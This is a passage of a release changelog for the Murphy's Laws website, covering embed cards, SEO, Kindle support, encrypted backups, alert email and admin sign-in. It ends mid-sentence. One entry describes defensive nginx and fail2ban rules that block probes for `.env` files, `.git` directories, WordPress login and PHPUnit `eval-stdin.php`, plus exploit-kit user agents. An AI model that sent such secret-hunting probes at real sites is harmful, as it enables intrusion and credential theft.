- Embeddable law cards. `/embed/law/:id` and `/embed/law-of-day` are standalone, noindexed pages meant for an
  iframe, and every law page advertises an oEmbed endpoint, `GET /api/v1/oembed?url=<law URL>`, so WordPress,
  Notion, Slack and similar sites can unfurl a law URL into the same card. The backend renders both (new
  `EmbedService`, nginx route, service-worker bypass), keep rendered cards for five minutes, and size the oEmbed
  and copied iframe height to the law text. The card styles live in `web/public/styles/embed.css` and use the
  shared tokens. The developers page documents the snippet and the endpoint.
- The Share menu on a law has "Copy embed code" and "Save as image" (the existing law image endpoint), plus "Share
  with your device" where the browser has the system share sheet. Embed copies and system shares are reported as
  `law_shared` with `share_method` `copy_embed` and `native_share`; image saves as `save_image`. If the system
  share sheet fails to open, the link is copied instead. Clicking a link inside a law card no longer also opens
  the law. The iframe
  and law-image helpers live in `shared/modules/law-embed.ts`. Web bumped to `3.4.42`; backend to `2.3.57`; root
  to `2.6.125`; iOS to `1.2.9 (25)`; Android to `1.2.10 (17)`.
- The copied iframe no longer uses an inline `style` attribute, which `design:conformance` forbids; it uses
  `frameborder="0"` and the card caps its own width. Web bumped to `3.4.43`; root to `2.6.126`; iOS to `1.2.10 (26)`;
  Android to `1.2.11 (18)`.
- The Share popover caps its height (`min(30rem, 100vh - 2rem)`) and scrolls, and the flip-above check uses that height,
  so the longer menu cannot be cut off on a short screen or near the bottom of a page (Novus review). Web bumped to
  `3.4.44`; root to `2.6.127`.
- oEmbed honors a `maxwidth` below 240 instead of returning a wider card, and Enter or Space on Save as image in a
  Favorites card no longer opens the law instead of downloading (Codex review). Web bumped to `3.4.45`; backend to
  `2.3.58`; root to `2.6.128`.
- `/img/Murphys-law-book.gif` now serves the Murphy's Law 25th Anniversary Edition cover, which crawlers were
  requesting and getting a 404. `/.well-known/tdmrep.json` now answers with the TDM reservation file (AI mining
  not reserved), matching what `robots.txt` already allows. Web bumped to `3.4.37`; root to `2.6.121`.
- `web/DESIGN.md` now has a "Kindle browser baseline" section recording the e-ink Kindle user agents the app
  detects (`Kindle/` and `Kindle Build/`), the unsupported features found so far (flex `gap`, range media
  queries, missing DOM methods), how the code handles them, and which items are still unverified (the engine
  version and the modern CSS listed in #203). Documentation only; no version bump. The old-engine regression
  check stays open in `TODO.md`, with a new item to verify the baseline on a device.

### Fixed

- The footer `<nav>` landmark is now labelled "Footer navigation" instead of the vague "Utility", so screen
  reader landmark lists identify it clearly next to the menu and breadcrumb navs. Web bumped to `3.4.52`;
  root to `2.6.138`.
- Law pages no longer share generic titles. 2,112 of 2,465 law pages were titled "Murphy's Law" or "Corollary", so
  search engines saw them as near-duplicates. Generic titles are now derived from the law text, descriptions are
  padded to a useful length and cut at word boundaries, and any remaining collisions get the law id. The static
  site and the client router build them with the same helper (`buildLawSeo`). The law schema `headline` and
  breadcrumb name follow the same rule.
- `/favorites` is `noindex, follow` and is no longer listed in `sitemap.xml`, since its content is per-user.
- `sitemap.xml` has a real `lastmod` on every URL and no longer emits `changefreq` or `priority`, which search
  engines ignore. Category dates come from their newest law. `shared/content/metadata.json` gained entries for the
  content pages that lacked a date.
- `/browse`, `/categories` and every category page now ship `BreadcrumbList` (and `CollectionPage` for the first
  two) in the static HTML instead of only after client-side rendering.
- Expanded the thin `/best-murphys-laws`, `/funniest-murphys-laws`, `/murphys-laws-about-technology` and
  `/calculator/buttered-toast` pages with sourced explanations and internal links.

- Added `npm run seo:audit` (`web/scripts/seo-audit.ts`) audits a built `dist/`: duplicate titles and descriptions,
  canonical and noindex mismatches, length limits, missing JSON-LD and sitemap hygiene. It exits non-zero on
  blocking problems. It reads the built HTML without regex tag stripping and decodes entities in a single pass.
  `npm run build` now runs it after the static build and fails on blocking problems.
- Review fixes: the client no longer rewrites the head of a prerendered law page, so titles the static build made
  unique stay unique; category list entries are named after the law text; `/favorites` sets `noindex` itself and the
  router resets the robots tag on client navigation; `lastmod` is left out when no real date is known; disambiguated
  titles and descriptions no longer put an ellipsis before the id. The Buttered Toast page now describes the
  calculator's actual inputs (Height of Fall, Gravity, Push Force, Butter Factor, Air Friction, Toast Density) and the
  funniest-laws page names the benign violation theory's authors. Web bumped to `3.4.39`; root to `2.6.122`; iOS to
  `1.2.8 (24)`; Android to `1.2.9 (16)`.
- Laws published after the last static build are served by the backend fallback, which now uses the same title,
  description and headline logic as the static site. The logic lives in `shared/modules/law-seo.ts`, imported by the
  web build, the web client and the backend. The fallback's JSON-LD now escapes every `<` as `\u003c`. Backend
  bumped to `2.3.56`; web to `3.4.41`; root to `2.6.124`.
- nginx now drops `docker-compose*.yml`, `Dockerfile*`, `readme.html` and `license.txt` probes with a
  444 so fail2ban counts them, instead of logging them as 404s.
- Sentry now drops the `queueMicrotask is not defined` `ReferenceError` (JAVASCRIPT-1A). It came from a headless
  Chrome crawler spoofing an iPhone user agent, whose stripped-down environment lacks `queueMicrotask`, which the
  Sentry SDK calls when the page is hidden; it is not our code. Web bumped to `3.4.36`; root to `2.6.119`.
- `BACKUP-RESTORE.md` now says the B2 bucket's 30-day Object Lock default is applied in compliance mode, which is
  what the console produced on the first backup, instead of recommending governance. It explains why compliance
  also covers a droplet key that holds `bypassGovernance` or `deleteFiles`, and tells the operator to confirm
  `Compliance Mode - Expires On` in one object's details after the first backup.
- Lockfile versions no longer drift from `package.json`. `npm run lockfiles:sync`
  (`scripts/sync-lockfile-versions.ts`) copies each `package.json` version into the lockfile fields that record
  it: the root and `backend/` lockfiles' own version lines, and the root lockfile's workspace entries, with the
  workspaces taken from the root `package.json`. It changes only those fields, so nothing is reformatted. The
  pre-commit hook runs it with `--stage` whenever a `package.json` is staged, so the lockfiles are fixed and
  staged instead of the commit being blocked, and a new `Lockfile sync` workflow runs it with `--check` on every
  pull request (add it to the required status checks). This is the drift that left `packages.backend.version` at
  `2.3.52` in the root lockfile after the backend bump to `2.3.53` (Codex review on #220). The ship skill and
  `AGENTS.md` also now say to review your own change before opening a pull request. Root bumped to `2.6.117`.
- The backup restore test's sample line now replaces CR and LF in a law's title or text with spaces before
  cutting it to 120 characters, so a law with a line break no longer spreads the emailed report's sample over
  several lines. A restored database with no laws now fails the test instead of passing with a blank sample, and
  a failed integrity check or query reports sqlite3's own error text. Backend bumped to `2.3.54`.
- The monthly backup restore test (`backend/scripts/test-backup-restore.sh`) printed an empty `Sample law:` line
  because its query, `SELECT title FROM laws LIMIT 1`, had no ordering and `title` is optional (most laws are
  single-line quotes with no title). It now selects the first law by `id`, showing its title, or its text when
  the title is missing or empty, cut to 120 characters so the emailed report stays on one line. Tests restore a
  backup for each of those cases. Backend bumped to `2.3.53` (also in the root lockfile's workspace entry);
  root to `2.6.116`.
- Pinned `minimatch` to `^11.0.1` through npm `overrides` in the root and `backend/` `package.json`, because `eslint`, `@eslint/config-array`, `@typescript-eslint/typescript-estree` and `glob` all cap it at `^10.x`, so Dependabot could not reach a non-vulnerable release and its security update run failed with `security_update_not_possible`. Both lockfiles now resolve `minimatch` to `11.0.3`; lint and all test suites pass against it. Remove the overrides once those packages ship releases that allow `minimatch` 11. Backend bumped to `2.3.52`; root to `2.6.115`.
- Resolved the production Sentry issues on `thcom`. Safari with blocked site data threw a `SecurityError`
  from `typeof localStorage` before the `try` in `getTheme` and `setTheme` could catch it, which broke the
  first render (JAVASCRIPT-11); the check now sits inside the `try`. Sentry now drops the iOS
  "browsing context is going away" `AbortError` (JAVASCRIPT-14) and the "Maximum call stack size exceeded"
  `RangeError` whose frames all name the current page itself, which is the Google iOS app's injected script
  and never our bundle (JAVASCRIPT-15 to 18); frames with no filename or any other URL keep the event, so a
  recursion bug in our own scripts is still reported.
  JAVASCRIPT-19 was a development-only `c.name` query fixed earlier (`c.title AS name`). Web bumped to
  `3.4.35`; root to `2.6.114`.
- The fail2ban filter for scanner hits (`config/fail2ban/filter.d-nginx-scanner.conf`) matched nothing on
  fail2ban 1.0.2, which strips the timestamp from each line before matching, so the jail would never have
  banned anyone. It now matches the `444` lines on the client address alone (ending in `\s`, since fail2ban
  trims a trailing space), documents the `fail2ban-regex` check to run after installing it, and a test pins
  the pattern. Web bumped to `3.4.34`; root to `2.6.113`.

### Added

- Encrypted off-site backups (issue #219), to a Backblaze B2 bucket at a different provider than the droplet.
  `backup-murphys.sh` encrypts the database and `.env` backups with GPG (AES-256, symmetric) on the droplet and
  uploads them with `rclone`'s native `b2` backend, naming each object with a timestamp so every run adds a new object (B2 versioning keeps any same-name rerun). Retention
  (30 days, like the local copies) is enforced by a B2 lifecycle rule: `OFFSITE_PRUNE=lifecycle` is the default, so
  the server never deletes from the bucket and its application key needs only list, read and write on the one
  bucket (`OFFSITE_PRUNE=server` remains for a bucket without Object Lock and needs `deleteFiles`). The docs set
  out a threat model for a compromised droplet: a single-bucket key without delete or governance-bypass rights,
  B2 versioning, Object Lock with a 30-day default retention (governance recommended, compliance explained), and
  the exact lifecycle rule. Cloudflare R2 is not supported because it has no versioning or Object Lock. When
  off-site is configured and any step fails, the run exits non-zero, logs `ERROR: Off-site copy: FAILED (...)` and
  emails the alert recipient; the local backup is kept. A config file that exists but gives no remote counts as
  misconfigured, not as "not configured". The setup is a root-only file on the server
  (`/etc/murphys-laws/offsite-backup.env` plus a passphrase file), so nothing secret is in the repo, and without it
  the run still logs `Off-site copy: not configured`. The logic is in the new `backend/scripts/backup-offsite.sh`,
  which the deploy installs beside the other scripts; the deploy now installs `backup-murphys.sh` strictly too, so
  an old copy can never keep running without the off-site step. The monthly `test-backup-restore.sh` gains test 9:
  the newest off-site database and env copies must exist, be under 30 hours old, download, decrypt, and pass
  `integrity_check`, a `laws` query and the SMTP key check, and no copy older than 35 days may be listed (that
  means the lifecycle rule is missing); an unconfigured off-site copy now fails that test. The
  daily report shows the last off-site result from the backup log (a warning, also in its summary, unless it is an
  `ok` under 30 hours old from the latest backup run, so one missed or interrupted run shows at the next report),
  and the reminder and cost reports no longer claim a "20/20" run or "off-site not configured".
  `BACKUP-RESTORE.md` documents the setup, a restore drill from a clean machine that uses only the bucket and the
  passphrase stored in a password manager (the passphrase must also live off the droplet), restoring from the
  bucket and passphrase rotation. Tests run the real scripts against a directory-backed fake `rclone` with the
  real `gpg` and `sqlite3`. Backend bumped to `2.3.55`; root to `2.6.118`.

- Scanner defense in `nginx.conf`. Requests for secrets, source control, CMS and PHP exploit paths
  (`/.env*`, `/.git/*`, `/wp-login.php`, PHPUnit `eval-stdin.php`, percent-encoded variants) and exploit-kit
  user agents such as `libredtail-http` now get `444` (connection closed, no response) before any other
  handling. Blocked hits are logged to `/var/log/nginx/scanner.log` instead of the main access log, so the
  daily log report's 404 count reflects real traffic. Added fail2ban filter and jail files under
  `config/fail2ban/` that ban repeat offenders for 24 hours (installed by hand on the droplet). The patterns
  match the URL path only, so searches such as `/browse?q=error.log` are never blocked, and the `www` and
  port 80 servers drop and log scanners the same way. Web bumped to `3.4.32`; root to `2.6.111`.
- Permanent redirects for old-site URLs that still get backlinks and bot traffic: `/murphy/*.html` pages go to
  the matching category, `/examples` or `/contact` (anything else under `/murphy/` goes home), `/old/index.htm`
  goes home, and `/apple-touch-icon-precomposed.png` goes to `/apple-touch-icon.png`.
- `/.well-known/traffic-advice` answers Google's prefetch proxy with a 200 instead of a 404.

### Fixed

- The backend admin GitHub sign-in startup test no longer fails on machines whose local `.env` sets some
  of the admin or OAuth variables (it blanks them first). Backend bumped to `2.3.51`.

### Changed

- Kindle detection matches e-ink Kindle user agents only (`Kindle/` and the newer Silk-based `Kindle Build/`),
  so colour Fire tablets keep ads, analytics and the full header. Web bumped to `3.4.31`; root to `2.6.110`.
- Tracked the remaining Kindle follow-ups in `TODO.md` (browser baseline docs, old-engine regression
  check, narrowing the Silk match, revisiting hidden "Script error." events). Root bumped to `2.6.109`.
- Kindle (e-ink) browser header keeps the search box, now shorter, and hides only the download and
  theme buttons. Web bumped to `3.4.30`; root to `2.6.108`.
- Kindle (e-ink) browser: no Google ads or analytics load (the ad script covered the top of the screen
  and threw opaque "Script error." events), the footer ad shell is hidden, the "M" badge no longer
  animates (the pulse ghosted on e-ink), its "Menu" tooltip is hidden, and the header is static (it was
  drawn over the page while scrolling) and no longer wraps the title.
  The "Something went wrong" banner now ignores opaque cross-origin "Script error." events, has a
  Refresh button that actually reloads the page (a link to the current URL did nothing on Kindle) and
  a Dismiss button. Removes the temporary on-screen error diagnostic. Web bumped to `3.4.29`; root to
  `2.6.107`.

### Added

- Origin Story page shows the rocket sled photo with alt text and a caption, served at
  `/img/sledtrk.jpg` (the path the old site used, so old emails and pages that still embed it keep
  working). The figure is added by the web app and the static prerender, not the shared markdown, so the
  mobile apps are unaffected. The build now fails if the prerendered Origin Story page loses its photo
  or the image is missing from the output. Web bumped to `3.4.26`; root to `2.6.99`.
- Added `.github/FUNDING.yml` so the repository shows a GitHub Sponsors button for `ravidorr`
  (the button is driven by this file, not by `package.json`). Root bumped to `2.6.91`.
- Admin "Sign in with GitHub" (#186). The admin page shows a sign-in button; an allowlisted GitHub
  login (`ADMIN_GITHUB_USERS`) gets an 8 hour signed session cookie (`HttpOnly`, `Secure`,
  `SameSite=Strict`, signed with `ADMIN_SESSION_SECRET`, stateless so rotating the secret signs
  everyone out) and no longer needs to paste a token. New routes
  `GET /api/v1/admin/auth/github`, `GET /api/v1/admin/auth/github/callback`,
  `GET /api/v1/admin/auth/session` (always `200`) and `POST /api/v1/admin/auth/logout`. The sign-in error page uses the admin stylesheet, with no inline styles. The callback checks a signed
  `state` cookie, answers `403` for a login that is not on the allowlist and shares the failed-login
  rate limit, which is checked (without using it up) before GitHub is contacted so a blocked client cannot keep
  causing outbound requests. Cookie-authenticated writes must send `X-Admin-Request: 1` and an `Origin` equal to
  `BASE_URL`. `ADMIN_API_TOKEN` keeps working (CLI, MCP and a collapsed "Use an API token instead"
  fallback in the page) with no CSRF requirement. New config: `GITHUB_OAUTH_CLIENT_ID`,
  `GITHUB_OAUTH_CLIENT_SECRET`, `ADMIN_GITHUB_USERS`, `ADMIN_SESSION_SECRET`; the deploy workflow
  reads the first two from the repository secrets `ADMIN_GITHUB_OAUTH_CLIENT_ID` and
  `ADMIN_GITHUB_OAUTH_CLIENT_SECRET` because secret names cannot start with `GITHUB_`.
  Backend bumped to `2.3.42`; root to `2.6.88`.

### Changed

- CodeQL no longer runs the Kotlin and Swift analyses on pull requests that do not touch `android/`, `ios/`,
  `shared/` or the design token sources (`web/DESIGN.md`, `web/styles/partials/variables.css`). The macOS Swift
  build was the slowest check on unrelated pull requests. Pushes to `main` and the weekly schedule still run every
  language. Root bumped to `2.6.105`.

- Admin sign-in redesign. The signed-out `/admin` page now shows one centered "Admin sign-in" card with a
  primary "Sign in with GitHub" button and an outline "Use an API token" toggle that opens the token form
  inline, replacing the two controls crammed into the page header. When GitHub sign-in is not configured
  the card shows the token form directly with a note saying why. The card uses the `card card--section`
  shell from `web/DESIGN.md`. Backend bumped to `2.3.50`; root to `2.6.104`.

- The daily report's "Pending approvals" link now points to `/admin` instead of `/api/v1/admin/ui`.
  `/admin` is the canonical page URL and `/api/v1/admin/ui` is the original alias; both serve the same
  page. The link now needs the host in `BASE_URL` to route `/admin` to the API (nginx and the Vite
  proxies already do). The admin page path now lives in one constant, `ADMIN_PAGE_PATH`, used by the router, the sign-in redirects and the report. Backend bumped to `2.3.49`; root to `2.6.103`.
- Added an npm `overrides` entry that pins `re2js` to `2.9.1` under `markdownlint`, fixing the quadratic-time
  lookbehind denial-of-service advisory GHSA-gg6h-894w-4m9c that failed the dependency audit.
  `markdownlint-cli2` and `markdownlint` are already at their latest releases and pin `re2js` `2.8.6`, so
  the override can be removed once `markdownlint` ships a patched `re2js`. Root bumped to `2.6.101`.
- iOS: the `Int: Identifiable` extension used for sheets is now `@retroactive`, which silences the Swift
  compiler warning that it could clash if Apple adds the conformance. All workflows use
  `actions/checkout@v7` and `actions/setup-node@v7` (already used by `dependency-audit.yml`), ending the
  Node.js 20 deprecation warning. iOS bumped to `1.2.6` / build `22`; root to `2.6.100`.
- `health-monitor.sh` is the only sender of production health alerts and no longer depends on SMTP (#198).
  - `health-check.ts` always runs its checks: without SMTP settings or a recipient it warns and skips only
    the email. A new `--no-email` mode reports by exit code and output only. Exit codes: `2` only for an
    invalid recipient, `3` passed with warnings that were not emailed, `4` the script failed unexpectedly;
    an exit `1` now always comes with a `Health check FAILED` line. Each check's timeout now covers reading
    the response body (an API that sent its headers and then stalled used to hang the run);
    `HEALTH_CHECK_TIMEOUT_MS` changes the 10 seconds.
  - `health-monitor.sh` runs it with `--no-email`, so one run sends at most one email and a missing SMTP
    setting can no longer stop the monitoring or the restarts. Only an exit `1` with that line counts
    towards a restart; a check that could not run (a crash, `tsx` or `node` missing, a timeout, being
    killed) sends a "could not run" alert and restarts nothing.
  - Mail is rate-limited. The outage is emailed once (retried on the next failing run if that mail could
    not be sent, and the mark expires after 6 hours), then the restart mail (its subject says so if
    `pm2 restart all` failed) and the critical mail as before. "Could not run" is sent at most once per
    exit code every 6 hours, "could not run after restart" has its own cooldown, and the slow-site warning
    is sent at most once a day. A healthy run clears only the outage mark, so a check that flaps does not
    mail on every flap, and a mail that could not be sent starts no cooldown. Malformed or future times in
    the state files count as due, and the monitor warns (and mails once) when it cannot save the failure
    count.
  - The run is bounded and cleaned up: one run at a time (a lock directory, taken over when stale), a
    `timeout 120` backstop where `timeout` exists, private temporary files removed on exit, state written
    atomically, and the failure count reset before a restart so a run killed during it cannot restart again
    at once. There is still no dead-man ping when the check could not run.
  - `HEALTH_CHECK_EMAIL_TO` now applies only to `health-check.ts` and `health-check.sh` run by themselves.
    Docs updated (`HEALTH-CHECK.md`, `SERVER_MAINTENANCE.md`, `.env.example`).
    Backend bumped to `2.3.48`; root to `2.6.96` (the numbers skip because the branch carried two commits
    that each bumped before they were squashed).
- No monitoring email goes to a built-in personal address any more; the recipient now comes from
  configuration.
  - Order: `ALERT_EMAIL`, then `EMAIL_TO` (the admin address the server already uses for notices).
    `health-check.ts` and `health-check.sh` also honor `HEALTH_CHECK_EMAIL_TO` first. Blank values count
    as unset. A recipient setting may be a comma-separated list; the shell scripts and `health-check.ts`
    send to each address and reject a list that contains an invalid one.
  - TypeScript (`health-check.ts` and the daily report) share one resolver and one list parser in
    `scripts/alert-recipient.ts`, and stop with an error when no recipient is configured or one is invalid
    (the daily report checks before it collects anything). Because cron has no environment, both read the
    recipient from the server's `.env` files, as the shell scripts do, skipping a file that cannot be read.
  - The five shell scripts that send mail (`health-check.sh`, `health-monitor.sh`, `ssl-monitor.sh`,
    `cost-optimization-report.sh`, `test-backup-restore.sh`) share a new `alert-email.sh`. It looks in the
    environment and then in `$ALERT_ENV_FILE`, the root `.env` and `backend/.env`, parsing the usual forms
    the way dotenv does and never executing the files. It checks the address, calls `mail` with `--`, and
    reports a distinct status for sent, no recipient, invalid recipient and mail failure. A script that
    cannot find the helper (beside itself, or under `$REPO_ROOT`) stops with
    `FATAL: cannot load alert-email.sh` instead of losing every alert. `vulnerability-scanner.sh` sends no
    email (the daily report includes its output), so its hard-coded address and unused `send_report` are
    simply removed.
  - With no address, the shell scripts warn on stderr and in syslog (`logger -t murphys-alerts`), skip the
    email, and exit with code `2` when the run would otherwise have succeeded, so cron notices. A run that
    failed for its own reasons keeps its own exit code, and a suppressed repeat alert is not a failure.
  - Alert logs and state are honest. `ALERT SENT` and the cooldown (`health-check.sh`) or once-a-day
    (`ssl-monitor.sh`) state are recorded only after `mail` accepted the message, so a dropped alert can no
    longer hide the next one. Failures log `ALERT NOT SENT (reason)` (`Report NOT emailed (reason)` in the
    report scripts), and `health-monitor.sh` no longer claims "Alert sent." regardless of the result. `mail`
    exiting 0 only means the local mail system accepted the message (documented).
  - `health-check.ts` no longer says "Alert email sent" when the email failed (it prints
    `ALERT EMAIL NOT SENT`) and uses distinct exit codes: `1` a check failed, `2` misconfigured (no SMTP
    settings, or a missing or invalid recipient), `3` only warnings and the alert could not be delivered.
  - `health-monitor.sh` ran `backend/scripts/health-check.mjs`, which no longer exists, so every run counted
    as a failed check. It now runs `health-check.ts` through `tsx`. Only a real failure (exit `1`) counts
    towards a restart; a check that could not run (exit `2`, or `126`/`127`/`137` when `tsx` or `node`
    cannot be started) sends a "could not run" alert and restarts nothing, and exit `3` counts as healthy.
  - Deploy: the workflow checks, in its own step before anything is uploaded, that `ALERT_EMAIL` or
    `EMAIL_TO` is set (a blank or whitespace-only secret counts as unset), and the server script checks that
    the monitoring scripts arrived before it changes anything live. `npm run deploy` makes the same file
    check before its first sync. The helper and the scripts that load it are installed with failures not
    ignored, and the cause is shown; `npm run deploy` now also installs `health-monitor.sh` and
    `ssl-monitor.sh`. The optional `ALERT_EMAIL` and `HEALTH_CHECK_EMAIL_TO` are left out of the server
    `.env` when their secrets are not set.
  - Docs: `shared/docs/HEALTH-CHECK.md` (which script honors which variable, exit codes, how to add or
    remove the secrets), `DEPLOY-MONITORING.md`, the backup-test guides, `DISASTER-RECOVERY.md` (the rebuilt
    `.env` now has a recipient), `GITHUB-SECRETS-SETUP.md`, `backend/README.md` and `.env.example`. Runbook
    examples use a `<your-email>` placeholder (the Emergency Contacts entry is kept), and the unused
    address in `log-analyzer.sh` is gone. In `render-daily-report.ts` the sendmail error now says why
    `sendmail` could not be started.
  - Tests run the monitoring scripts in a sandbox with a fake `mail` that records each argument, a local
    SMTP server and site for `health-check.ts`, the whole of `health-monitor.sh` with a fake `tsx` and
    `pm2`, the daily report's cron entry point with no environment, and the extracted alert functions of the
    other scripts.
  - In production, monitoring email now goes to the `EMAIL_TO` secret's address unless `ALERT_EMAIL` (or,
    for the health check, `HEALTH_CHECK_EMAIL_TO`) is set. Backend bumped to `2.3.45`; root to `2.6.93`.
- `.env.example` reorganized into sections with a header explaining where to copy it and that every
  variable is optional, a default noted for each variable, and a single `BASE_URL` entry that now
  covers the admin GitHub sign-in as well as the daily report. Added the variables the code
  reads that were missing (`VITE_API_URL`, `VITE_SITE_URL`, `WEB_DIST_PATH`, `PM2_PATH` and the
  `HEALTH_CHECK_*` settings) and a note that `FACEBOOK_APP_SECRET` is not read by any code yet.
  Root bumped to `2.6.90`.
- MCP Release workflow: the registry-version logic now lives in `scripts/mcp-registry-state.ts`
  with unit tests built from a multi-version registry response (it reads the entry the registry
  flags as latest and fails loudly when that is ambiguous), replacing inline `jq`. The workflow
  checks npm and registry state before installing anything and exits early when both already
  have the version, and it only triggers on paths that change the published package
  (`mcp/src`, `mcp/bin`, `mcp/package.json`, `mcp/server.json`, `mcp/tsconfig.build.json`,
  `mcp/README.md`). Root bumped to `2.6.87`.

### Fixed

- Kindle and other older e-ink browsers: removed reliance on flex `gap` so headings, proof-point
  pills, and action buttons keep their spacing (#203); the static header now includes primary
  navigation links, so it works without JavaScript (#204); the build now emits a transpiled legacy
  bundle with polyfills, and the static Law of the Day shows a real law instead of an "Enable
  JavaScript" message (#205). The legacy build emits its CSS as a file instead of injecting it at
  runtime, and the design conformance scan skips only the generated core-js polyfill bundle. Older
  browsers also get small DOM polyfills (`replaceChildren`, `replaceWith`, `after`, `toggleAttribute`)
  and a timeout-signal fallback for `AbortSignal.timeout`, so views no longer throw and leave a blank
  page. If the first render still throws, the router restores the prerendered page and reports the
  error to Sentry instead of leaving a blank page. The service worker does not precache the legacy
  bundles. Web bumped to `3.4.27`; root to `2.6.102`.

- Backend coverage no longer prints a `'const' declarations must be initialized` parse error: the
  type declaration files (`backend/src/admin-ui/*.d.ts`) are now excluded from coverage like other
  non-runtime files. They hold only types, and the totals are unchanged (100% statements, branches,
  functions and lines). Backend bumped to `2.3.43`; root to `2.6.89`.
- The MCP Release workflow now asks the registry for the latest version only
  (`version=latest`). The search endpoint lists every published version, so the first match
  could be an older release, which made the workflow try to re-publish an existing version
  and fail after every MCP change merged to main. Root bumped to `2.6.86`.

### Security

- Upgraded `vitest` and `@vitest/coverage-v8` to `4.1.12` in every workspace, which pulls in
  the patched `@vitest/mocker` `4.1.12` and clears the four open Dependabot alerts (root and
  backend lockfiles). Dev-only dependencies. Backend bumped to `2.3.41`; root to `2.6.85`.

### Added

- Admins can change the category of a submitted law. `POST /api/v1/admin/laws/:id`
  accepts `category_id` (a positive integer: 400 `category_id must be a positive integer`
  if malformed, 400 `Unknown category` if no such category exists), which replaces all of the law's categories with that one in
  the same transaction as the other edits, so category listings, counts and filters
  update at once. The admin list also returns every category, the moderation page has a
  category selector on each law, and the audit log line records the previous and new
  category ids. Submitters cannot edit categories; this stays an admin action.
  Backend bumped to `2.3.40`; root to `2.6.84` (lockfiles kept in sync).

- The admin moderation page is now served at `https://murphys-laws.com/admin`
  (and `/admin` locally and through the Vite dev and preview servers). The backend serves it at
  `/admin` with the same token rules and security headers as `/api/v1/admin/ui`
  (still available), nginx proxies `/admin` to the API, the service worker lets it
  pass through uncached (including `/admin/`), nginx shows the normal 404 page when
  the admin is disabled, and `robots.txt` disallows it for every crawler group, including the named ones. Docs and tests updated.
  Backend bumped to `2.3.39`; web to `3.4.23`; root to `2.6.83`.

- Daily email report now has a "Pending approvals" section with the number of submitted
  laws waiting for review and, when there are any, a link to the admin moderation page
  built from the configured `BASE_URL` (falling back to the site URL; the path is
  `/api/v1/admin/ui`). A zero count says so and omits the link; if the count cannot be
  read (including a missing database or a hung query) the report still sends, flags the
  count as unavailable, and logs the failure. The report script reads `BASE_URL` from the
  environment or the root/backend `.env`, since the cron launcher does not load it. A `BASE_URL` that is not a plain http(s) URL (for example one with a query or fragment) is logged and ignored. Backend bumped to `2.3.38`; root to `2.6.82`.

- Thank-you email to the submitter when an admin approves a pending law that has a
  valid email address (new `law-approval-email-template` and
  `EmailService.sendLawApprovedEmail`). It needs SMTP, goes to one plain address, never
  blocks moderation, and is recorded in `laws.approval_email_sent_at` (migration 018)
  so approving a law again does not email twice; a failed send is retried by the next
  approval. The admin API returns `thank_you` (`queued` or `skipped` with a reason) and
  the page says whether one is being sent or why not. Failures are logged by law id and
  error codes only. Backend bumped to `2.3.37`; root to `2.6.81`.

- Moderation tooling for submitted laws: token-protected `GET /api/v1/admin/laws`
  and `POST /api/v1/admin/laws/:id` endpoints (list by status with search, approve,
  reject, edit text/title, admin notes, with a 409 on concurrent edits) and a
  standalone page at `/api/v1/admin/ui`. Everything is disabled (404) unless
  `ADMIN_API_TOKEN` is set to 32+ characters; the deploy workflow writes it to the
  server `.env` from the GitHub secret of the same name and warns when it is empty.
  Failed admin logins are rate limited, changes are logged, and admin routes stay out
  of the public OpenAPI spec. Request bodies are capped at 16 KB and the page
  handles conflicts, deleted laws, malformed replies, and concurrent refreshes.
  CORS now allows the `Authorization` header.
  Backend bumped to `2.3.35`; root to `2.6.79`.

### Fixed

- Search index no longer drops a published law when it is updated without its text or
  title changing (admin notes, category). The update triggers from migration 015 had no
  guaranteed order, so the removal could undo the re-insert; migration 019 removes the old
  entry BEFORE the update, inserts AFTER it, and rebuilds the index from published laws.
- Law of the day no longer returns 404 (and breaks the deploy health check) when the
  featured law is unpublished; a new published law is picked instead.
- Resolved CodeQL findings in the admin page DOM test by parsing the page HTML
  instead of stripping `<script>` tags with a regular expression.

### Changed

- Daily Status Report: drop bullets from the law of the day, performance,
  traffic, backup, log analysis, nginx, and path traversal/command injection
  sections in favour of label/value and plain rows; add subheadings and up to 10
  distinct example requests per HTTP error status to the nginx section
  (`errorSamples` from `log-analyzer.sh`); parse the status from the field after
  the quoted request. No dependency changes (the MCP package and its lockfile entries are untouched). Backend bumped to `2.3.34`; root to `2.6.78`.

### Fixed

- Harden the Daily Status Report: log the collector name and error to stderr
  (`/var/log/daily-report.log`) when the PM2, log analysis, backup, resource
  peak, vulnerability, or cost collectors fail, and let `daily-report.sh` use the
  `tsx` installed in `backend/node_modules` instead of downloading it through
  `npx` on every run. Failure-logging tests mock `execFileSync` so they run no
  host commands. Backend bumped to `2.3.35`; root to `2.6.79`.

- Restore the Daily Status Report's API status, PM2 status, and log analysis:
  tolerate the banner and `[PM2]` diagnostics `pm2 jlist` prints before its JSON, and ignore non-numeric
  nginx status fields (`"-"` from malformed requests) in `log-analyzer.sh`.
  Backend bumped to `2.3.33`; root to `2.6.77`.

- Resolve the high-severity dependency audit findings: update `vite` to `7.3.7`
  (launch-editor and dev-server advisories) and `markdownlint-cli2` to `0.24.0`
  (pulls in `markdown-it` `15.0.3` and a patched `braces`). Web bumped to
  `3.4.22`; root to `2.6.76`.

### Changed

- Identify each browser to Novus analytics with a random, stable visitor id kept
  in localStorage instead of the agent's own anonymous id, so funnels, retention
  and usage totals count this sign-in-free site's visitors. The id is generated
  in the browser, never derived from anything, and is read only on the canonical
  production host. If storage or randomness is unavailable the agent falls back
  to its anonymous id. Existing visitors restart under new ids. Root bumped to
  `2.6.76`; web to `3.4.22`.

- Automate MCP npm and registry releases with version-contract checks and
  idempotent post-merge publication. Root bumped to `2.6.69`.

- Pin patched `smol-toml` and `katex` versions under the Markdownlint CLI
  toolchain via npm overrides because upstream still declares vulnerable exact
  ranges, and remove the corresponding dependency audit exceptions. Root bumped
  to `2.6.65`.

- Harden Lighthouse CI: warm up preview routes before collection, assert LCP and
  CLS on the **median** of three runs, and use a **3000 ms** CI LCP ceiling while
  documenting **2500 ms** as the product target in `web/DESIGN.md`. Root bumped
  to `2.6.66`.

- Replace GitHub automatic CodeQL setup with a repository-owned advanced
  workflow that scans Actions, JavaScript/TypeScript, Python, Ruby, Android
  Kotlin, and iOS Swift using explicit native builds where required, and disable
  GitHub default CodeQL setup so advanced SARIF uploads are accepted. Root bumped
  to `2.6.64`.

- Document the approved advanced CodeQL workflow design for complete
  interpreted and native language coverage.

- Add a blank line between README badges and the introduction.

### Changed

- Add verified Shields.io badge rows to the root README.

### Fixed

- Discover `npm` dynamically for Android `exportDesignTokens` (NVM, version
